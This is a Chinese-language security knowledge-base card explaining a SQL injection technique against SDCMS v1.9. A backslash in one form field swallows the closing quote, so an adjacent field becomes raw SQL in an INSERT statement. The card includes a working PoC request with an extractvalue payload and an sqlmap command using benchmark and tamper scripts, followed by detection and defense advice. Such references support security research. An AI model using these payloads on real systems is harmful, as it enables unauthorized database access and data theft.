---
id: web-generic-sqli-insert-adjacent-params-backslash-quote-swallow
title: INSERT 相邻双可控参数 + 反斜杠吞引号：单引号被 ENT_QUOTES 实体化且反斜杠未被过滤时的注入构造
type: scenario
domain: web
path: web/generic/sqli
technique: insert-adjacent-params-backslash-quote-swallow
tags:
- sqli
- php
- insert
- backslash
- quote-escape
- htmlspecialchars
- ent-quotes
- filter-bypass
- sqlmap
- benchmark
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1230
  verified_at: '2026-12-14T07:56:02+08:00'
  notes: 已对照原文全文与15张图核对；filterExp 正则反斜杠未被过滤与 ^select 仅锚定首分支、address 与 remark 相邻列、extractvalue 报错进日志、本地 MySQL 重放 XPATH root 回显、sqlmap benchmark 加 between/greatest 取 current-user 均与图一致；与既有解题场景多参数注释桥接卡机制不同不重复；SDCMS v1.9 版本按原文标题标注设置；未本地复现
affected_versions: SDCMS v1.9（原文标题标注为最新版；未给出修复版本）
url: /docs/web/generic/sqli/web-generic-sqli-insert-adjacent-params-backslash-quote-swallow/
draft: false
kb_aliases:
- 反斜杠吃掉闭合引号
- 相邻参数注入
- 不用单引号注入
- ENT_QUOTES 下 SQL 注入
- 两个可控参数挨着
- insert 相邻列注入
---

## 一句话结论

当全局过滤把参数做 `htmlspecialchars($v, ENT_QUOTES)`（单引号实体化/拦截）但反斜杠未被过滤时，若 INSERT 语句中有两个**列顺序相邻**的可控参数：第一个参数传 `x\` 让其闭合引号被反斜杠吃掉，第二个参数的开引号随即成为字符串终点，其后剩余内容变成裸 SQL——可用 `,<表达式>,<补列>,...,)#` 在第二个参数位置注入，并用 benchmark/extractvalue 等未被黑名单覆盖的函数完成时间盲注或报错注入。

## 原理

- 前提一：应用对参数做 `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`（单双引号实体化），同时黑名单过滤 `'`、`insert/update/delete/sleep/load_file/outfile` 等关键词——常规引号闭合不可用。
- 前提二：反斜杠必须能到达 SQL。本文 filterExp 正则用 PHP 单引号字符串书写：源码里的 `\\` 经 PHP 解析变成单个 `\`，在正则中把后面的 `|` 转义成字面竖线，**反斜杠本身反而不在黑名单**；且 `^select` 的锚点只作用于第一个分支，字符串中间的 `select` 不被拦截（可写 `(select user())`），而 `sleep`/`update` 任意位置都会被拦（改用 `benchmark`/`extractvalue`）。
- INSERT 结构：`values (...,'address','remark','0','0',...)`。第一个参数 address 传 `aa\`：SQL 中 `'aa\'` 的 `\'` 是转义引号，字符串不闭合，一直延续到 remark 的开引号——该引号成为字符串的终点；于是 remark 值开引号之后的 `,1 and extractvalue(...),1,1,1,1,1)#` 全部成为裸 SQL：注入表达式占据 remark 列，`,` 补齐后续列，`#` 注释掉尾部。
- 为什么必须"相邻"：若两个可控参数之间隔着不可控列（如 truename 与 remark 之间有 mobile/tel），反斜杠吞引号后中间的静态值无法配对，语法必然错误；只有列顺序相邻才能让第二个参数的开引号恰好终结第一个参数的字符串。
- 同类单参数变体：反斜杠也可吞掉后续**静态** SQL 尾部（如 `') AND password = ('`），见关联卡；本卡是"第二个可控参数提供收尾与注入内容"的构造。

## 触发条件

- PHP 应用用字符串拼接构造 INSERT，其中两个请求参数在列顺序上相邻且完全可控。
- 单引号被 ENT_QUOTES 实体化或黑名单拦截，但反斜杠未被过滤（正则书写错误、只转义不删反斜杠等）。
- 参数无 intval/长度截断等干扰；注入表达式能避开关键词黑名单（`select` 放字符串中间、`benchmark` 代 `sleep`、`extractvalue` 代 `updatexml`）。
- 业务前置可满足（本文下单接口要求商品 id 命中查询、按配置可能要求登录）。

## 利用步骤

1. 审计 INSERT 语句的参数来源，找列顺序相邻的两个完全可控参数（本文 address 与 remark）。
2. 第一个参数传 `x\`；第二个参数传 `,<SQL 表达式>,<补足剩余列的占位>,...,)#`，先在本地 MySQL 重放整条 INSERT 验证语法。
3. 报错注入：`extractvalue(1,concat(0x7e,(select user()),0x7e))`（update 被拦时用 extractvalue；输出可能只进日志文件）；时间盲注：`benchmark(5000000,md5(0x...))`（sleep 被拦）。
4. sqlmap 适配：`--technique=T --test-filter=benchmark` 强制使用 benchmark 载荷（默认先试 sleep 会失败）；目标把 `<>` 实体化导致比较载荷失效时，用 `--tamper=between,greatest` 把比较符改写成 BETWEEN/GREATEST。

## PoC

原文请求（下单接口，address 与 remark 相邻）：

```text
POST /sdcms1.9/?c=other&a=order&id=1
Content-Type: application/x-www-form-urlencoded

truename=aaa&mobile=18888888888&pronum=1&address=aa\&remark=,1 and extractvalue(1,concat(0x7e,(select user()),0x7e)),1,1,1,1,1)#
```

落库 SQL（原文日志/本地重放）：

```sql
insert into sd_order (...,`address`,`remark`,`ispay`,`isover`,`createdate`,`postip`,`userid`)
values (...,'aa\',',1 and extractvalue(1,concat(0x7e,(select user()),0x7e)),1,1,1,1,1)#','0','0',...)
-- 本地 MySQL 重放报：ERROR 1105 (HY000): XPATH syntax error: '~root@localhost~'
```

sqlmap（benchmark + 比较符改写）：

```bash
sqlmap.py -r req.txt --dbms=mysql --technique=T --test-filter=benchmark \
  --current-user -v 3 --tamper=between,greatest
# 最终载荷形如：...,1 AND 6663=IF((ORD(MID((...CURRENT_USER()...),15,1)) NOT BETWEEN 0 AND 96),BENCHMARK(5000000,MD5(0x...)),6663),1,1,1,1,1)#
```

## 变体与关联

- 关联：[[web-generic-sqli-backslash-quote-blacklist-hex-union-session-ssti]]（反斜杠吞掉静态尾部 `') AND password = ('` 的单参数构造）。
- 关联：[[web-generic-sqli-keyword-blacklist-stripslashes-split-backslash-bypass]]（关键词拆分 + stripslashes 还原的另一种反斜杠用法）。
- 关联：[[web-generic-sqli-cmseasy-language-admin-id-benchmark-blacklist-bypass]]（sleep 被拦时 benchmark 时间盲注的通用性）；[[web-generic-sqli-sqlmap-tamper-chain-waf-bypass]]（sqlmap 多 tamper 组合）。
- 变体：第二个参数位置也可直接做 UNION/堆叠（取决于拼接上下文与 DB 驱动）；反斜杠不可用时退回数字型注入或编码类绕过。
- 边界：参数化查询/`mysql_real_escape_string` 正确转义反斜杠则失效；过滤器正确匹配 `\` 时失效；相邻参数之一被 intval 强制类型时不可用。

## 检测与防御

- 防御：参数化查询/PDO 绑定；确需拼接时用 `mysql_real_escape_string`（同时转义引号与反斜杠）并加类型强转；INSERT 前对列做白名单映射。
- 检测：参数值出现 `\` 后跟 `,`、`#`、SQL 函数（extractvalue/benchmark 等）；同一请求中相邻字段携带可疑表达式；MySQL 日志/应用日志出现 XPATH syntax error 等报错注入特征。
- 加固：统一 ORM/查询构造器；错误日志不落 SQL 原文或限制访问；WAF 关注 `\',` 组合与 benchmark/extractvalue 关键字。
